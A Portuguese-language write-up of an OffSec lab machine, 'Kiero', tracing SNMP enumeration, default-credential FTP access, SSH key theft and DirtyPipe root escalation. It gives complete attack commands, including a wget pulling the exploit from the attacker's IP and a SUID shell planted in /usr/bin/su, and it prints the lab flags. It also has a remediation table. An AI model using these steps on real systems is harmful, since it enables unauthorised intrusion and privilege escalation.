---
tags: [pentest, ctf, writeup, offsec, snmp, ftp, dirtypipe, linux]
alvo: "192.168.131.149"
hostname: "oscp"
plataforma: "OffSec"
servico: "SNMP / FTP / SSH"
cve: "CVE-2022-0847"
nivel: "Medium"
status: "rooted"
data: "2026-09-30"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Kiero (192.168.131.149)

> **📁 Artefatos:** ver pasta [`www/`](www/) — `dirtypipe` (binário pré-compilado CVE-2022-0847)

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração SNMP](#fase-2--enumeração-snmp)
- [Fase 3 — Foothold via FTP + SSH](#fase-3--foothold-via-ftp--ssh)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios (DirtyPipe)](#fase-5--escalação-de-privilégios-dirtypipe)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → SNMP (161/udp) + FTP (21) + SSH (22)
  → SNMP bruteforce → community string "public"
    → snmpwalk → script /home/john/RESET_PASSWD exposto
      → FTP kiero:kiero → id_rsa de john baixada
        → SSH john@192.168.131.149 com chave privada
          → CVE-2022-0847 DirtyPipe → root
```

**Resumo executivo:** Kiero expõe um script de reset de senha via SNMP. Executando o reset, a conta `kiero` volta à senha padrão, permitindo login FTP. No FTP há a chave SSH privada de `john`. Via DirtyPipe (kernel 5.9.0) escala-se para root.

---

## Como pensar neste alvo

- **Observação inicial:** SNMP na 161/UDP — raro em labs, sinaliza que é o vetor principal
- **Restrição:** Sem senhas conhecidas; FTP anônimo não funciona de forma útil
- **Pergunta ofensiva:** "O que o SNMP expõe quando consultado com community string padrão?"
- **Hipótese:** `NET-SNMP-EXTEND-MIB` frequentemente expõe scripts de automação com informações sensíveis
- **Teste → resultado:** `snmpwalk` revelou script `/home/john/RESET_PASSWD` que redefine a senha de kiero para o padrão

---

## Conceitos para iniciante total

### SNMP (Simple Network Management Protocol)

- **O que é:** protocolo UDP para monitoramento de dispositivos; versão 1/2c usa "community string" como senha
- **Por que o bug existe:** community string `public` é o padrão de fábrica e raramente é alterada; sem autenticação real em SNMPv2c
- **Efeito prático:** qualquer pessoa com a community string lê todas as informações expostas — processos, arquivos, extensões
- **Analogia:** quadro de avisos no corredor da empresa — qualquer visitante pode ler

### NET-SNMP-EXTEND-MIB

- **O que é:** extensão do net-snmp que executa scripts externos e expõe a saída via SNMP
- **Por que o bug existe:** admins usam para monitorar serviços, mas frequentemente expõem dados sensíveis inadvertidamente
- **Efeito prático:** scripts de manutenção (reset de senha, backup) ficam visíveis a qualquer um que consulte o SNMP

### CVE-2022-0847 (DirtyPipe)

- **O que é:** vulnerabilidade no subsistema de pipes do kernel Linux ≥ 5.8 que permite sobrescrever conteúdo de arquivos read-only
- **Por que o bug existe:** flag `PIPE_BUF_FLAG_CAN_MERGE` não era inicializada corretamente, permitindo que dados de um pipe "vazassem" para páginas de cache de arquivos adjacentes
- **Efeito prático:** qualquer usuário pode sobrescrever `/etc/passwd`, injetar em binários SUID — escalação imediata para root
- **Analogia:** poder reescrever qualquer livro da biblioteca mesmo sem permissão de edição

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP do alvo | `192.168.131.149` |
| IP do atacante (tun0) | `192.168.45.167` |
| Ferramentas | `nmap, hydra, snmpwalk, ftp, ssh, dirtypipe` |
| Wordlist SNMP | `/usr/share/wordlists/seclists/Discovery/SNMP/common-snmp-community-strings.txt` |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas (TCP + UDP)

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.149
nmap -sU -p161 --open -Pn -n 192.168.131.149
```

**Saída obtida:**

```
PORT    STATE SERVICE
21/tcp  open  ftp (vsftpd 3.0.3)
22/tcp  open  ssh (OpenSSH 8.2p1 Ubuntu 4ubuntu0.5)
80/tcp  open  http (Apache httpd 2.4.41)
161/udp open  snmp
```

**O que observar:** SNMP na 161/UDP — vetor principal de enumeração. FTP (21) como destino após obter credenciais.

### Etapa 2 — Versões

```bash
nmap -p21,22,80 -sC -sV -oN /tmp/nmap_kiero.txt 192.168.131.149
```

**Saída relevante:**

```
21/tcp open  ftp   vsftpd 3.0.3
22/tcp open  ssh   OpenSSH 8.2p1 Ubuntu 4ubuntu0.5
```

---

## Fase 2 — Enumeração SNMP

### Descobrir community string

```bash
hydra -P /usr/share/wordlists/seclists/Discovery/SNMP/common-snmp-community-strings.txt \
  snmp://192.168.131.149
```

**Saída obtida:**

```
[161][snmp] host: 192.168.131.149   login:    password: public
```

### Dump completo via snmpwalk

```bash
snmpwalk -v2c -c public 192.168.131.149 NET-SNMP-EXTEND-MIB::nsExtendObjects
```

**Saída crítica:**

```
NET-SNMP-EXTEND-MIB::nsExtendCommand."RESET_PASSWD" = STRING: /home/john/RESET_PASSWD
NET-SNMP-EXTEND-MIB::nsExtendOutput1Line."RESET_PASSWD" = STRING: Resetting kiero password to default
```

**Versão do kernel via SNMP:**

```bash
snmpwalk -v2c -c public 192.168.131.149 .1.3.6.1.2.1.1.1.0
```

```
STRING: Linux oscp 5.9.0-050900-generic #202010112230 SMP
```

**Kernel 5.9.0 → vulnerável ao CVE-2022-0847 (DirtyPipe).**

---

## Fase 3 — Foothold via FTP + SSH

### Login FTP com credenciais padrão (após reset)

```bash
ftp 192.168.131.149
# login: kiero
# senha: kiero
```

**Saída obtida:**

```
230 Login successful.
ftp> ls
id_rsa
id_rsa.pub
id_rsa_2
```

**Baixar chave SSH:**

```bash
ftp> get id_rsa /tmp/kiero_id_rsa
```

**Ajustar permissões:**

```bash
chmod 600 /tmp/kiero_id_rsa
```

### Login SSH como john

```bash
ssh john@192.168.131.149 -i /tmp/kiero_id_rsa
```

**Saída obtida:**

```
Welcome to Ubuntu 20.04.5 LTS (Focal Fossa)
john@oscp:~$
```

---

## Fase 4 — Pós-exploração

**Reconhecimento imediato:**

```bash
id && uname -a
```

```
uid=1001(john) gid=1001(john)
Linux oscp 5.9.0-050900-generic #202010112230 SMP
```

**Flag de usuário:**

```bash
cat /home/john/local.txt
```

```
dedffbe7d68a91049855ed6efad98b10
```

---

## Fase 5 — Escalação de Privilégios (DirtyPipe)

**Verificar sudo e SUID:**

```bash
sudo -l          # sem permissão
find / -perm -4000 -type f 2>/dev/null   # binários padrão, nada incomum
```

**Vetor: DirtyPipe (kernel 5.9.0).**

**Transferir exploit:**

```bash
# No alvo (john):
wget http://192.168.45.167:8080/dirtypipe -O /tmp/dirtypipe
chmod +x /tmp/dirtypipe
```

**Executar o exploit:**

```bash
/tmp/dirtypipe /usr/bin/su
```

**Saída obtida:**

```
Backing up /usr/bin/su to /tmp/su.bak ...
Injecting payload into /usr/bin/su...
Done! Run /tmp/sh -p to get root shell.
```

**Ler proof.txt:**

```bash
echo 'cat /root/proof.txt' | /tmp/sh -p
```

**Flag de root:**

```
2857c164f154a534a27b31db6d475152
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| FTP anônimo com TIMEOUT no `ls` | Modo passivo bloqueado pelo firewall | Usar `ftp -A` (modo ativo) ou `passive` off no prompt |
| `/tmp/sh -p -c "cmd"` sem output | Flag `-c` não funciona via SSH não-interativo | Usar pipe: `echo 'cmd' \| /tmp/sh -p` |
| SSH `WARNING: UNPROTECTED PRIVATE KEY FILE!` | Permissões erradas na chave | `chmod 600 /tmp/kiero_id_rsa` |
| DirtyPipe "permission denied" | Arquivo alvo já modificado | Restaurar com `/tmp/su.bak` e tentar novamente |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| SNMP community string padrão | Configuração não alterada após instalação | Alterar community string; usar SNMPv3 com autenticação |
| Script de reset exposto via SNMP | Admin usou EXTEND sem auditar o que expõe | Remover entradas `extend` desnecessárias do snmpd.conf |
| Chave SSH privada em servidor FTP | Credenciais armazenadas em local compartilhado | Nunca armazenar chaves privadas em servidores acessíveis |
| CVE-2022-0847 DirtyPipe | Kernel 5.9.0 sem patch de segurança | Atualizar kernel; aplicar patches de segurança |

---

## Glossário

- **SNMP** — Simple Network Management Protocol; protocolo UDP de gerenciamento de rede
- **Community string** — senha do SNMP v1/v2c; `public` é o padrão universal
- **NET-SNMP-EXTEND-MIB** — extensão que executa scripts via SNMP e expõe sua saída
- **CVE-2022-0847 (DirtyPipe)** — bug no kernel Linux ≥ 5.8 que permite sobrescrever arquivos read-only
- **SUID shell** — shell com bit SUID; herda o UID do dono ao executar
- **euid** — effective user ID; UID com que o processo opera; DirtyPipe seta euid=0

---

## Cadeia de exploração resumida

```
nmap -sU → SNMP (161/udp)
  → hydra snmp → community "public"
    → snmpwalk NET-SNMP-EXTEND → RESET_PASSWD + kernel 5.9.0
      → ftp kiero:kiero → get id_rsa
        → chmod 600 + ssh john@... -i id_rsa
          → cat local.txt → dedffbe7d68a91049855ed6efad98b10
            → wget dirtypipe → ./dirtypipe /usr/bin/su
              → echo 'cat /root/proof.txt' | /tmp/sh -p
                → 2857c164f154a534a27b31db6d475152  ✓
```
